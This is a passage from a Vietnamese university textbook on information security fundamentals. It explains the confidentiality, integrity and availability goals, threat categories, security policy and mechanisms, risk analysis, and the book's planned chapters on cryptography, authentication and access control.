2. Đảm bảo tính nguyên vẹn (Intergrity): đảm bảo tài sản không thể bị sửa đổi, bị làm giả bởi những người không có thẩm quyền.


## Trang 14
<a id="p14"></a>

Cơ sở An toàn Thông tin – 2014
13 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
3. Tính khả dụng, hay sẵn dùng (Availability): đảm bảo tài sản là sẵn sàng để đáp ứng sử dụng cho người có thẩm quyền
Một giải pháp ATBM xây dựng cần nhằm đạt được cả 3 mục tiêu cơ bản trên một cách hài hòa. Cần phân biệt sự khác biệt giữa tính mật và tính nguyên vẹn. Có những tấn công phá vỡ tính nguyên vẹn nhưng không phá vỡ tính mật và ngược lại.
Nếu ta gửi thông tin trên đường truyền mạng công cộng mà có kẻ bên ngoài xem lén được (qua việc tóm và đọc các gói tin gửi qua các nút trung gian thuộc địa phận ta không kiểm soát được), đó là tính mật đã bị vi phạm. Nếu kẻ gian can thiệp sửa đổi, dù chỉ 1 bit trên những gói tin này (mặc dù chúng có thể không đọc hiểu được), và người nhận tin không phát hiện ra sự thay đổi đó, thì tính nguyên vẹn đã bị xâm phạm. Mặc dù ta không thể ngăn chặn việc sửa đổi tùy tiện khi các gói tin đi qua các điểm trung gian không thuộc quyền kiểm soát, nếu ta phát hiện được (ở phía máy nhận) sự thay đổi trái phép, thì ta có thể yêu cầu phát lại cho đúng. Như vậy tính nguyên vẹn vẫn được coi là đảm bảo. Tính khả dụng bị vi phạm khi kẻ thù hay kẻ tấn công tìm cách ngăn chặn sự truy nhập dịch vụ của một hệ thống, làm tập thể người dùng bị khó khăn hoặc bị từ chối liên tục trong việc kết nối hay khai thác dịch vụ. Ví dụ điển hình nhất là trường hợp hệ thống bị tấn công từ chối dịch vụ (DoS: denial-of-service), sẽ được nghiên cứu chi tiết ở chương 8. Chúng ta có thể đưa ra rất nhiều ví dụ thực tế để minh họa (sẽ nêu và phân tích thêm sau này). Các kỹ thuật mật mã là các công cụ cơ bản nhằm xây dựng dịch vụ đảm bảo tính mật và tính nguyên vẹn.
A.2 Phân loại các đe dọa
Để đưa ra giải pháp đảm bảo các mục tiêu căn bản nói trên, nhà thiết kế giải pháp phải phân tích tìm hiểu tất cả các mối đe dọa có thể xảy ra đối với HTTT của mình, dựa trên hiểu biết chung về các loại đoe dọa cơ bản. Có 4 loại cơ bản sau:
- Bóc tin mật (disclosure): kẻ tấn công tìm cách “nghe” lén/trộm (snooping) các thông tin mật, thưởng là thông qua kỹ thuật tóm bắt các gói tin gửi qua các điểm trung gian.
- Lừa đảo (deception): kẻ tấn công can thiệp thay đổi các thông tin làm người nhận hiểu nhầm hoặc xử lý nhầm, gây ra thiệt hại hoặc quyết định sai. Các tấn công cụ thể thường gọi là: sửa đổi (modification), cắt ghép (spoofing), từ chối phát, từ chối nhận …
- Gián đoạn (disruption): kẻ tấn công sửa đổi thông tin điều khiển làm hệ thống nạn nhân bị gián đoạn, phần nào rối loạn.


## Trang 15
<a id="p15"></a>

Cơ sở An toàn Thông tin – 2014
14 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
- Chiếm đoạt (usurpation): kẻ tấn công sửa đổi thông tin điều khiển qua đó cướp đoạt quyền điểu khiện hệ thống hoặc phá hỏng hay làm ngừng trệ hệ thống
Trong các loại tấn công nói trên lại có nhiều dạng tấn công cụ thể, hoặc mô hình cụ thể khác nhau. Các dạng tấn công bóc tin mật thường là thụ động, tức là kẻ địch không sửa đổi thông tin. Các dạng tấn công khác, chủ động tác động lên thông tin và dữ liệu, thường là nguy hiểm hơn, tùy vào mức độ tác động. Thậm chí kẻ địch có thể tác động lên thông tin để tìm cách thao túng toàn bộ kênh thông tin mà các bên tham gia liên lạc không hề biết. Điển hình nhất là sơ đồ tấn công kẻ-ngồi-giữa (the-man-in- the-middle attack), trong đó kẻ tấn công nham hiểu, có khả năng xen vào giữa hai bên
A và B, bóp méo thông tin gửi từ cả hai phía mà không để lộ ra. Cơ chế bóp méo hai phía này là rất nham hiểm, khiến cho cả hai bên không thể nhận ra, vì hai sự bóp méo từ hai phía là rất khớp nhau, không để xảy sai lệch.
Để đảm bảo bao quát hết các mối đe dọa và có giải pháp chắc chắn, cần lưu ý hai nguyên tắc quan trọng trong đánh giá phân tích các mối đe dọa:
- Phải tính đến tất cả các khả năng mà kẻ địch có thể thâm nhập. Kẻ địch thường thử mọi cách có thể được để hòng thâm nhập phá hoại cho nên không được phép giả sử rằng kẻ sẽ tấn công chỉ ở một số điểm này mà không ở những chỗ khác, nói cách khác phải đề phòng cả những khả năng khó tin nhất. Nguyên tắc này làm cho việc thẩm định về bảo mật trở nên rất khó, do tất cả các khả năng bị phá hoại phải được tính đến.
- Tài sản phải được bảo vệ cho đến khi hết giá trị sử dụng hoặc hết ý nghĩa mật.
Nếu chúng ta không đứng vững trước các loại tấn công trên, nhiều thiệt hại trong hệ thống máy tính có thể xảy ra:
1. Xoá: kẻ địch xoá tệp dữ liệu quan trọng hoặc sao chép đè.
2. Sửa đổi:
- Sửa đổi chương trình có thể gây ra chương trình bị treo ngay lập tức hoặc một thời điểm nào đó sau này (logic bomb -"mìn hẹn giờ"). Hoặc là nó có thể khiến cho chương trình hoạt động và tạo ra những hiệu ứng không trong thiết kế, chẳng hạn như sửa đổi trái phép quyền truy nhập.
- Sửa đổi dữ liệu có thể gây ra bằng nhiều hình thức: nhồi nhét để chế biến các thông báo giả (salami attack).
3. Can thiệp: Ăn trộm chương trình, dữ liệu. Phá hoại tính bí mật của các dữ liệu thông qua cá phương pháp nghe trộm (wiretaping, monitoring, electromagnetic radiation...)


## Trang 16
<a id="p16"></a>

Cơ sở An toàn Thông tin – 2014
15 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Rất khó phát hiện những xâm phạm vào tính nguyên vẹn của tài sản vì chương trình/dữ liệu không hề bị thay đổi mà chỉ bị lộ bí mật.
- Truyền dự liệu giữa các điểm phân tán dễ làm bộc lộ dữ liệu, tạo nên nhiều điểm tấn công cho những kẻ xâm nhập để sửa đổi dữ liệu.
- Chia sẻ tài nguyên và điều khiển truy nhập trở nên một vấn đề hóc búa.
A.3 Chính sách và cơ chế
Khởi nguồn của một giải pháp ATTT là việc xây dựng một bộ chính sách. Chính sách (policy) là một phát biểu ở mức khái quát, qui định những điều nên làm và không nên làm. Một định nghĩa khái quát về giải pháp ATTT chính là tập hợp các chính sách xây dựng nó. Chính sách này được xây dựng trên cơ sở đã khảo sát phân tích kỹ các mối đe dọa tiềm năng. Chính sách chỉ là một phát biểu chỉ ra sự yêu cầu, mong muốn của lãnh đạo tổ chức. Tự nó không thực hiện được chính nó, mà cần một cơ chế
(mechanism) hoạt động, cài đặt cụ thể để có thể áp đặt những yêu cầu, mong muốn này vào đời sống công việc hàng ngày của tổ chức và hệ thông thôn tin của nó. Cơ chế thể hiện một hệ thống qui định chi tiết, trong đó bao gồm những qui định kỹ thuật và những qui định mang tính thủ tục.
Thông thường đưa ra tập chính sách không phải là một cá nhân nào đó, mà (và nên) là một hội đồng, qui tụ các chuyên gia và lãnh đạo quản lý, không chỉ trong giới hạn chuyên môn công nghệ thông tin mà còn các mảng khác như nghiệp vụ, tài chính, quản lý, nhân sự. Tức là mọi mặt hoạt động của công ty, vì an ninh thông tin chung sẽ ảnh hưởng và bị ảnh hưởng tới mọi khía cạnh, góc độ trong một hệ thống doanh nghiệp, tổ chức. Chính sách có thể biểu đạt bằng nhiều ngôn ngữ khác nhau, có thể bằng các mệnh đề toán học, chính xác cao nhưng khó hiểu, hoặc ngôn ngữ tự nhiên, dễ hiểu nhưng dễ gây nhập nhằng, thiếu chính xác. Vì vậy người ta đã thiết kế công cụ riêng, được gọi là ngôn ngữ chính sách (policy languages) để đảm bảo sự cân bằng giữa tính chính xác và sự dễ hiểu.
Vì có thể được tạo ra từ nhiều nguồn gốc, nhiều quan điểm của nhiều chuyên gia lĩnh vực khác nhau, các chính sách có thể mâu thuẫn nhau, dẫn tới khó khăn trong việc tích hợp chung vào hệ thống. Sự vênh nhau trong chính sách có thể dẫn tới những điểm yếu, những “lỗ hổng” tiềm năng mà một kẻ đối địch có thể khai thác để tấn công.
Những điểm yếu hay “lỗ hổng” này thường được gọi là điểm dễ bị tổn thương, nhạy cảm về ATBM (security vulnerability). Vì vậy trong việc xây dựng chính sách, khâu tích hợp cần được làm rất cẩn thẩn để phát hiện và giải quyết các bất đồng có thể nảy sinh giữa các chính sách (thường tạo ra bởi các chuyên gia ở lĩnh vực khác nhau).
Mục đích chung của giải pháp an toàn thông tin chính là bảo vệ hệ thống, mà nói cho cùng chính là bảo vệ sự toàn vẹn của các chính sách an toàn, không để cho chúng bị vi phạm. Dưới góc độ này, chúng ta có thể thấy 3 mục tiêu cụ thể là: 1) phòng chống không cho kẻ tấn công có thể vi phạm (đấy là lý tưởng nhất); 2) phát hiện tấn công vi


## Trang 17
<a id="p17"></a>

Cơ sở An toàn Thông tin – 2014
16 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội phạm (càng sớm càng tốt); và 3) khôi phục sau tấn công, khắc phục hậu quả: sau khi đẩy lùi tấn công, khắc phục tình hình, khôi phục sự đảm bảo của các chính sách.
A.4 Kiểm tra và Kiểm soát
Chỉ có chính sách và cơ chế là chưa đủ vì trong thực tế, một cơ chế xây dựng nên có đáp ứng tốt hoặc tồi cho việc đảm bảo áp đặt được chính sách đó. Ta cần phải có công cụ kiểm tra, đánh giá độ đáp ứng của cơ chế đối với việc áp đặt chính sách, tức là trả lời câu hỏi “liệu có thể tin đến mức độ nào khả năng một hệ thống có đáp ứng đúng những yêu cầu đặt ra cho nó?”. Công cụ kiểm trả và kiểm soát (assurance) sẽ cho phép ta điều khiển tốt hơn việc đồng khớp được chính sách và cơ chế. Để làm được điều này, các kỹ thuật tiêu biểu của công nghệ phần mềm có thể được áp dụng trong toàn bộ quá trình xây dựng giải pháp phần mềm; đó là các bước kỹ thuật: xây dựng đặc tả (specification), thiết kế (design) và cài đặt (implementation).
Đặc tả là một kỹ thuật đi liền với pha phân tích yêu cầu (requirement analysis) trong công nghệ phần mềm. Các yêu cầu ở đây chính là các chính sách (thường phát biểu ở dạng khái quát) và các đặc tả sẽ cho phép mịn hóa các yêu cầu thành các yêu cầu nhỏ hơn, các bước công việc với yêu cầu riêng phải làm để thỏa mãn được 1 yêu cầu khái quát của chính sách. Các đặc tả cũng có thể được biểu đạt được bằng cả 2 ngôn ngữ, hình thức (mệnh đề toán học) và phi hình thức (ngôn ngữ tự nhiên), và cũng có thể ở các cấp độ khác nhau của khái quát (high-level) hay chi tiết, cụ thể (low-level).
Đặc tả khái quát thường dùng cho mô tả hệ thống chung hoặc các modul phân hệ lớn, còn đặc tả chi tiết áp đụng cho các mo-dul, thành tố nhỏ bên trong.
Thiết kế là công việc đưa ra các kiến trúc, các mô hình cài đặt nhằm đảm bảo hệ thống hoạt động đúng theo yêu cầu của đặc tả. Thông thường bản thiết kế là một tập hợp các sơ đồ thể hiện việc giải quyết theo từng mức trừu tượng. Ban đầu hệ thống được nhìn như một sơ đồ khái quát cao, sau đó sẽ được làm mịn dần bằng các sơ đồ bộ phận chi tiết hơn, có mức trừu tượng thấp dần, cho đến khi đạt mức chi tiết có thể sử dụng trực tiếp cho việc lập trình tạo mã cho hệ thống máy tính. Việc cài đặt là sự hiện thực hóa các sơ đồ chi tiết, cho từng phân hệ, từng module, và tích hợp lại.
Quá trình thực hiện giải pháp thông qua các mức đặc tả, thiết kế và cài đặt, sẽ giúp cho việc kiểm soát được dễ dàng, vì tất cả mọi khâu thực hiện đều có định nghĩa rõ ràng, cái vào, cái ra cụ thể, cũng như bộ tài liệu xây dựng dần, chu đáo. Phương châm chung là mỗi công việc to hay bé phải có đặc tả yêu cầu và mô hình thực hiện, từ đó dễ dàng đánh giá chất lượng sản phẩm cuối và độ thỏa mãn với mục tiêu ban đầu.


## Trang 18
<a id="p18"></a>

Cơ sở An toàn Thông tin – 2014
17 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
A.5 Xung quanh chủ đề điều hành (operational issues)
Phân tích chi phí-lợi nhuận (cost-benefit analysis)
Đây là một chủ đề quan trọng, phải được xem xét kỹ càng khi lựa chọn giải pháp. Giải pháp cho ATTT đối với một hệ thống cụ thể có thể có nhiều, có thể do tổ chức tự xây dựng nên, hoặc do các công ty tư vấn khuyến nghị, mỗi giải pháp sẽ có những yêu-nhược điểm riêng cùng với giá thành khác nhau. Đôi khi một giải pháp đơn giản là không làm gì mới cả, cũng là một giải pháp chấp nhận được, nêu phân tích cho thấy chi phí để khôi phục hệ thống (chẳng hạn như chỉ là việc quét, diệt virus và cài lại các phần mềm thông dụng) là rẻ tiền hơn so với các giải pháp ATTT được nêu.
Phân tích rủi ro (risk analysis)
Đây cũng là một vấn đề điển hình thường được cân nhắc trước khi đầu tư cho một giải pháp an ninh, thường là tốn kém đáng kể. “Có bảo vệ hay không?”,” bảo vệ đến mức độ nào?” là các câu hỏi cần quyết định. Dựa vào việc phân tích rủi ro sẽ có thể xảy ra nêu không thực hiện biện pháp cụ thể nào đó, người ta có thể đưa ra quyết định tương ứng, để chọn lựa giải pháp hiệu quả nhất, vừa giảm thiểu rủi ro, vừa không gây chi phí lớn quá mức chịu đựng.
Va chạm với luật và lệ
Một số công ty đa quốc gia thường gấp vấn đề này khi phát triển một chính sách an toàn chung trên nhiều quốc gia mà họ đặt tổ chức kinh doanh. Nhiều khi những chính sách bảo mật đã được hoàn thiện và chấp nhân tại chính quốc và 1 số quốc gia nào đó lại không thể được chấp nhận, hoặc gây sự phản đối nào đó (do các lề thói, thói quen không thành văn) ở môi trường của một quốc gia mà công ty này bắt đầu khai phá thị trường. Vì vậy những chính sách ATTT cũng cần phải được xem xét lại, có sự thương lượng và chỉnh nắn cho phù hợp với môi trường mới. Công ty Google vì đã không làm tốt điều này mà phải rút, không tổ chức kinh doanh tại thị trường Trung
Quốc.
Các vấn đề xung quanh con người và tổ chức
Quyền lực và trách nhiệm. Hai điều này phải sánh đôi cân bằng. Một người được trao trách nhiệm phụ trách về an ninh thông tin, thường là một chuyên gia ICT có tuổi đời còn trẻ, cũng phải được trao một quyền lực đúng mức căn cứ theo hệ thống cấp bậc trong tổ chức. Thiếu quyền lực tương ứng phù hợp, người dù có năng lực cao cũng không thể hoàn thành trách nhiệm khó khăn, đặc biệt trong một địa hạt mà sự thiếu hiểu biết về nó có thể có ở các cấp rất cao. Chẳng hạn nếu một vị trí lãnh đạo của công ty coi thường không tuân thủ qui định nào đó (ví dụ như về lựa chọn mật khẩu) mà phụ


## Trang 19
<a id="p19"></a>

Cơ sở An toàn Thông tin – 2014
18 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội trách về an ninh đặt ra, thái độ đó sẽ lây lan ra các nhân viên khác, làm phá vỡ sự nghiêm minh chặt chẽ cần thiết để đảm bảo các chính sách được tuân thủ.
Ảnh hưởng của động cơ lợi nhuận. Các công ty doanh nghiệp thường bị lôi kéo rất mạnh bởi động cơ phải đầu tư cho có lãi, không đầu tư nhiều tiền vào dự án nào khi không sinh được lợi nhuận. Điều đó tạo một tình thế trớ trêu vì đầu tư vào ATTT sẽ tiêu tốn nhiều tiền mà không sinh ra lợi nhuận trực tiếp; người ta thường chỉ thấm thía sự cần thiết của ATTT khi đã bị thiệt hại đáng kể do bị tấn công khai thác các điểm yếu của hệ thống thông tin.
Quan hệ giữa con người. Các giải pháp cần có các chính sách thỏa đáng xem xét các mối đe dọa có thể đến từ các đối tượng con người khác nhau; người ta thường tập trung quan tâm đến các khả năng tấn công từ bên ngoài mà ít chú ý đến các khả năng tấn công từ bên trong. Những mối đe dọa từ phía bên trong đương nhiên là nguy hiểm hơn nhiều, và nên nhớ chúng có thể đến từ không chỉ nhân viên hiện thời của tổ chức, công ty mà còn từ các nhân viên cũ, đã thôi việc hoặc đã bị sa thải (loại này còn nguy hiểm hơn do bất mãn gây ra).
Chế tạo quan hệ xã hội (social engineering) là một chủ đề đáng nói ở đây: kẻ tấn công có thể giả mạo và bịa đặt những mối quan hệ với các cá nhân có vị trí quan trọng của một tổ chức, và thông qua đó lừa gạt các nhân viên quản trị ICT (thường còn trẻ) để chiếm quyền điều khiển các tài khoản quan trọng, và ăn cắp thông tin qui giá của công ty.
A.6 Vòng đời an toàn thông tin
Toàn bộ khảo sát trên cho chúng ta một bức tranh toàn thể về quá trình xây dựng một giải pháp an toàn thông tin. Tóm tắt lại, quá trình này gồm các bước: khảo sát tìm hiểu các mối đe dọa → xây dựng chính sách bảo vệ → xây dựng đặt tả yêu cầu từ khái quát đến cụ thể → xây dựng thiết kê mô hình → cài đặt giải pháp → vận hành và điều hành. Quá trình này có thể lặp lại nhiều lần tạo thành các chu trình, được gọi là vòng đời an toàn thông tin. Sự lặp lại nảy thông thường được tiến hành khi có những yêu cầu mới nảy sinh, hoặc những sự thay đổi, đổi mới đến từ phía môi trường công việc, nghiệp vụ. Sự thay đổi của các chức năng thuần túy nghiệp vụ có thể dẫn đến những mối đe doại mới, tức là làm nảy sinh việc cập nhật và hoàn thiện bộ chính sách, … tức là chúng ta bắt đầu một chu trình mới để cập nhật lại giải pháp ATTT.


## Trang 20
<a id="p20"></a>

Cơ sở An toàn Thông tin – 2014
19 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Hình vẽ 1. Vòng đời an toàn
B. NỀN TẢNG CƠ SỞ CỦA NGƯỜI KỸ SƯ AN TOÀN THÔNG TIN
Ở trên chúng ta đã làm quen với một cách nhìn toàn thể vào bài toán xây dựng giải pháp an toàn thông tin cho một hệ thống thông tin cụ thể, nó thể hiện phần nào cái toàn cảnh, khó khăn và thách thức mà một người chuyên gia ATTT (chịu trách nhiệm cao) phải đương đầu. Một kỹ sư trẻ mới tốt nghiệp đại học thì không bị yêu cầu phải có những kiến thức đủ sâu và rộng để bao quát hết, nhưng khung nhìn trên cho thấy thực tế đòi hỏi những gì ở một chuyên gia ATTT, và tạo ra động lực để một sinh viên có thể phấn đấu trong quá trình học đại học cũng như đoạn đường rèn luyện lâu dài sau đó để có thể trở thành một chuyên gia thực thụ.
Giáo trình này sẽ cung cấp cho các bạn sinh viên một cơ sở ban đầu về học vấn, về các phương pháp kỹ thuật cơ bản trong an toàn thông tin, và quan trọng nhất là một phương pháp tư duy phân tích bài bản, hệ thống để từ đó các bạn có thể tự mình tiếp tục rèn luyện, hoàn thiện tới những trình độ cao hơn trong nghệ nghiệp chuyên môn, đặc biệt là khi đã có cơ hội cọ sát thực tế khi đã ra trường.
Mục này sẽ đưa ra một cái nhìn lướt về các kiến thức cơ sở sẽ được trình bày trong toàn giáo trình. Với người kỹ sư, có 4 thuật ngữ và cũng là phạm trù cơ bản khi nói về ATTT là: điểm yếu, dễ tổn thương (vulnerability) của hệ thống; mối đe dọa
(threat); tấn công (attack); và biện pháp phòng chống (control, security measure). Ba phạm trù đầu phản ánh các mức độ của kiến thức của chúng ta khi khảo sát các khả năng một hệ thống có thể bị tấn công cho đến khi những loại tấn công thực sự đã xảy ra. Mục 1 của chương này đã giới thiệu khá rõ nét về các phạm trù này.
Phạm trù cuối bao gồm tất cả những phương pháp có thể có để loại trừ các mối nguy hiểm và các tấn công thực sự. Có thể tạm liệt kê các biện pháp để điều khiển kiểm soát an toàn và bảo mật của một HTTT như sau:
1. Điều khiển thông qua phần mềm:
- Các tiêu chuẩn về mã hoá, kiểm tra và bảo trì.


![is-textbook trang 20](../assets/is-textbook/p0020.webp)


## Trang 21
<a id="p21"></a>

Cơ sở An toàn Thông tin – 2014
20 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
- Các hệ điều hành.
- Các cơ chế điều khiển riêng của các chương trình. Ví dụ: các hệ quản trị cơ sở dữ liệu lớn đều có cơ chế quản lý quyền truy nhập (access control)
2. Điều khiển thông qua phần cứng:
- Các thiết bị cho việc định danh người sử dụng hệ thống
- Phần cứng cho các thuật toán mã hoá.
3. Điều khiển qua các chính sách (policies):
Như đã nói ở phần trên, ví dụ như các nội qui an toàn trong lao động (điển hình là qui chế về việc bắt buộc người sử dụng trong hệ thống liên tục định ký thay đổi mật khẩu).
Quan điểm xây dựng và cấu trúc chung của giáo trình
Như đã nói ở phần đầu chương, giáo trình được xây dựng theo tiếp cận truyền thống với tiếp cận dưới-lên (trình bày các kiến thức kỹ thuật cơ sở trước khi khảo sát các vấn đề ATTT trong thực tế), nhưng tác giả có chú ý đến quan điểm làm sao tiếp cận tốt nhất với nhu cầu nhân lực thực tế. Đó chính là lý do của sự ra đời chương mở đầu này. Về nội dung chính của giáo trình, theo tiếp cận truyền thống, chúng tôi lựa chọn trình bày trước những khối kiến thức kinh điển, đã được nghiên cứu sớm nhất trong lĩnh vực, như cơ sở lý thuyết mật mã và ứng dụng, bài toán xác thực, bài toán điều khiển quyền truy nhập; sau đó đi vào khảo sát một số nội dung chọn lọc trong rất nhiều bài toán mở của thực tế. Cấu trúc chung của giáo trình gồm 4 phần như sau.
Phần I có tên là “Cơ sở Lý thuyết Mật mã và ứng dụng”, gồm 5 chương từ 1 đến
5. Phần này trình bày một cách khái lược và đơn giản hóa các kiến thức cơ sở của Mật mã học, từ đó nêu lên những nguyên lý ứng dụng cơ sở của nó trong ATTT.
Phần II có tên là “Kiểm soát hệ thống”, gồm chương 6 và 7. Phần này trình bày khái quát về hai phương thức điều khiển an toàn then chốt là xác thực và điều khiển truy nhập.
Phần III có tên là “Khảo sát một số lĩnh vực cụ thể trong thực tế”, gồm các chương 8 và 9, trình bày một số nét khái quát trong hai lĩnh vực “nóng” của thực tế là an ninh mạng Internet và mã độc và an toàn phần mềm.
Phần IV là phần đọc thêm, chỉ gồm chương 10, trình bày một số kiến thức nâng cao về giao thức mật mã và ứng dụng rộng rãi của chúng trong nhiều lĩnh vực kể cả lý thuyết và thực tế của ATTT.
Đây là giáo trình nhằm phục vụ chính cho các sinh viên các chương trình khác nhau của Đại học Bách khoa, bao gồm hệ cử nhân kỹ thuật, hệ kỹ sư và kỹ sư tài năng, và hệ cao học. Mặc dù vậy giáo trình cũng có thể được sử dụng cho việc tự học (kết hợp với bộ slides trình bày của tác giả để tại trang web cá nhân). Để tiện phối hợp phục


## Trang 22
<a id="p22"></a>

Cơ sở An toàn Thông tin – 2014
21 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội vụ giảng dạy cho các chương trình khác nhau, mỗi chương chính của giáo trình (từ 1 đến 9) thường bao gồm hai dạng kiến thức:
- Kiến thức chuẩn: có thể sử dụng cho chương trình cử nhân kỹ thuật và kỹ sư.
- Kiến thức mở rộng: có thể sử dụng cho chương trình kỹ sư tài năng (hoặc các chương trình đặc biệt tương đương) và chương trình cao học. Trong mỗi chương, mỗi mục thuộc phần mở rộng này được đánh dấu
★
để phân biệt.
Phần tiếp sau đây của chương sẽ đưa ra những mô tả khái quát cho mỗi khối kiến thức chính của giáo trình.
Các nội dung cơ bản của giáo trình
Giáo trình này chủ yếu trình bày về các kiến thức, phương pháp và kỹ thuật cơ sở trong xây dựng các biện pháp nói trên. Sau đây ta sẽ điểm qua các phương pháp và chủ đề chính.
Ứng dụng khoa học mật mã.
Ban đầu là một kỹ thuật mang tính thủ công, phát triển hẹp chủ yếu trong các lĩnh vực nhạy cảm đòi hỏi tính bảo mật cao như quân sự, ngoại giao, lý thuyết mật mã hay còn gọi là khoa học mật mã (KHMM) đã trở thành một chuyên ngành lớn, có chiều sâu về mặt lý thuyết và chiều rộng về ứng dụng thực tế. KHMM ngày nay đã trở thành một cơ sở lý thuyết đầy đủ cho việc xây dựng các phương pháp hình thức (có mô hình mang tính toán học, có khả năng chứng minh được, có thể phân tích định lượng) cho các kỹ thuật đảm bảo an toàn thông tin (nói chung, không chỉ riêng bảo mật) và cả các kỹ thuật phá an toàn, tấn công (được nghiên cứu để làm công cụ phản biện cho các kỹ thuật xây dựng). Tức là, KHMM đã trở thành một nền tảng cơ bản, ít nhất là về phương pháp hình thức, cho việc xây dụng và phân tích đánh giá các giải pháp ATTT (mà không chỉ giới hạn trong bảo mật). Dựa vào lý thuyết mật mã ta có một công cụ nền tảng để sáng tạo ra những mô hình thuật toán và xây dựng các kiến trúc an toàn bảo mật. Kinh điển nhất là mô hình truyền tin bảo mật (thường người ta chỉ nghĩ đến nó thông qua tên gọi KHMM), bên cạnh đó là xác thực danh tính, xác thực thông điệp, chia sẻ bí mật chung, các giao dịch an toàn đa dạng, …
Một cách tóm tắt, có thể định nghĩa KHMM là một lĩnh vực khoa học mà ở đó các nhà chuyên môn cố gắng xây dựng các phương pháp hình thức (formal method) để tạo dựng các hệ thống an toàn (secure system) với các tính năng hoạt động đa dạng, như lưu trữ và xử lý thông tin, truyền tin giữa các thành phần hệ thống, mà tất cả các tính năng phải được đảm bảo an toàn trong sự có mặt của các thế lực đối địch
(adversary). Mặc dù lý thuyết mật mã đã phát triển rất nhanh (thực sự hình thành như


## Trang 23
<a id="p23"></a>

Cơ sở An toàn Thông tin – 2014
22 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội một ngành khóa học từ đầu thập kỷ 50 của thế kỷ 20 và phát triển nhanh trong khoảng
30 năm trở lại đây), những nền tảng kinh điển có thể nói là đã hình thành, chủ yếu là qua các khám phá trong khoảng trước và trong thập kỷ 80. Kinh điển này bao gồm lý thuyết về công cụ mật mã cơ sở như sau: hệ thống mật mã đối xứng (symmetric key cryptosystem), hệ mật mã phi đối xứng hay khóa công khai (public key cryptosystem), các hệ xác thực và chữ ký điện tử, các hàm băm (một chiều) mật mã, các giao thức thống nhất khóa và một số giao thức mật mã cơ bản khác.
Trình bày về kinh điển của một lý thuyết nặng về toán học trong khung cảnh của một trường đại học thiên về kỹ thuật ứng dụng là hơi khó, nhưng tác giả hy vọng đã đưa ra một tiếp cận phù hợp, cố gắng trình bày được các tư tưởng chính trong khi lược bỏ bớt các yếu tố nặng về phương pháp toán hình thức. Phần nào, có thể coi như giáo trình là một hướng dẫn làm quen với một ngành lý thuyết khó, cố gắng tóm bắt các ý tưởng quan trọng có sức thúc đẩy khả năng tư duy, đồng thời làm quen với việc sử dụng chúng vào thực tế.
Các phương pháp xác thực
Bài toán xác thực được coi là một bài toán cơ bản trong ATTT, trong đó hệ thống cần cung cấp giải pháp để cho các bên liên lạc có thể xác thực được danh tính đúng và sự có mặt tồn tại thực sự của nhau, cũng như sự đúng đắn, toàn vẹn của các thông điệp truyền gửi giữa chúng. Mục tiêu chính là phát hiện các kẻ giả mạo danh tính, hoặc thông tin bị giả mạo. Có nhiều phương pháp để giải quyết vấn đề, trong đó có phần lớn được xây dựng từ KHMM, nhưng cũng có những phương pháp khác. Chữ ký điện tử chính là một công cụ cơ bản để giải quyết các vấn đề xác thực nêu trên, ứng dụng công cụ mật mã. Có các phương pháp xác thực danh tính khá phong phú như sử dụng mật khẩu (dựa trên bí mật mà đối tượng biết), sử dụng thẻ (đồ mà đối tượng có), ứng dụng đặc điểm sinh trắc học (yếu tố bản thể của đối tượng) và thông tin địa điểm
(đối tượng đang ở đâu).
Các phương pháp điều khiển truy nhập
Điều khiển truy nhập là một chủ đề chính khác trong ATTT, xét từ góc độ hệ thống quản lý sự khai thác tài nguyên của người sử dụng (NSD, user). Sau khi hệ thống chấp nhận một NSD đăng nhập (nhờ vượt qua pha xác thực), hệ thống cần đưa ra các quyết định cho phép NSD được truy nhập các tài nguyên cụ thể nào (tệp dữ liệu, thư mục, cổng truyền tin, …) với các quyền khai thác cụ thể nào (đọc, ghi, xóa, thực hiện chương trình, …). Có nhiều mô hình khác nhau thể hiện nhiều góc độ xử lý vấn đề và miền ứng dụng của mô hình; đó là: mô hình ma trận truy nhập (Matrix Access


## Trang 24
<a id="p24"></a>

Cơ sở An toàn Thông tin – 2014
23 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Control), mô hình tùy nghi (discretionary access control, DAC), mô hình cưỡng chế
(Mandarory AC), mô hình dựa vai trò (Role-based AC).
Các phương pháp và kỹ thuật ATTT của lĩnh vực chuyên biệt
Ta đã điểm qua các cơ sở nền tảng chung của ngôi nhà ATTT; ngoài ra còn rất nhiều chủ đề quan trọng khác nhưng nằm trong các lĩnh vực hẹp khác nhau của khoa học máy tính. Qua phần trình bày có tính dẫn dắt từ đầu chương, chúng ta có thể hình dung rằng bài toán ATTT là hết sức phức tạp, ở đây tất cả các yếu tố đều phải được tính đến để bảo vệ. Trong khi đó bản thân các hệ thống tin học cần bảo vệ lại hết sức đa dạng và phong phú làm cho các vấn đề cần nghiên cứu càng trải rộng ra, tưởng như không thể bao quát hết. Vì vậy, người ta có thể chia các vấn đề về ATTT thành các lĩnh vực cụ thể khác nhau với: ATBM trong mạng truyền tin, trong các hệ điều hành, trong xây dựng phần mềm, trong cơ sở dữ liệu hay trong các mô hình thương mại điện tử...
Các lĩnh vực hẹp này của ATTT cũng có nhiều vấn đề chung như bảo mật, đảm bảo tính toàn vẹn, xác thực danh tính, điểu khiển truy nhập (tức là các vấn đề thuộc nền tảng chung) nhưng cũng có những vấn đề quan trọng mang yếu tố riêng của lĩnh vực mà ta không thể nêu hết ở đây. Trong phần sau của giáo trình, căn cứ vào thời lượng của một môn học trong chương trình đại học, tác giả chỉ chọn lọc trình bày một số chủ đề ATTT chuyên biệt có tính phổ biến cao nhất như trong ATTT trong mạng Internet,
ATTT trong xây dựng chương trình phần mềm và đối phó với mã độc (đặc biết là trong phần mềm ứng dụng Web). Chúng tôi cũng cung cấp một chương đọc thêm (chương
10), giới thiệu một cách hệ thống và khai quát về các giao thức mật mã và ứng dụng to lớn của chúng trong giao dịch an toàn nói chung, mà có thể ứng dụng trong các lĩnh vực khác nhau như thương mại điện tử, truyền thông mạng, CSDL …
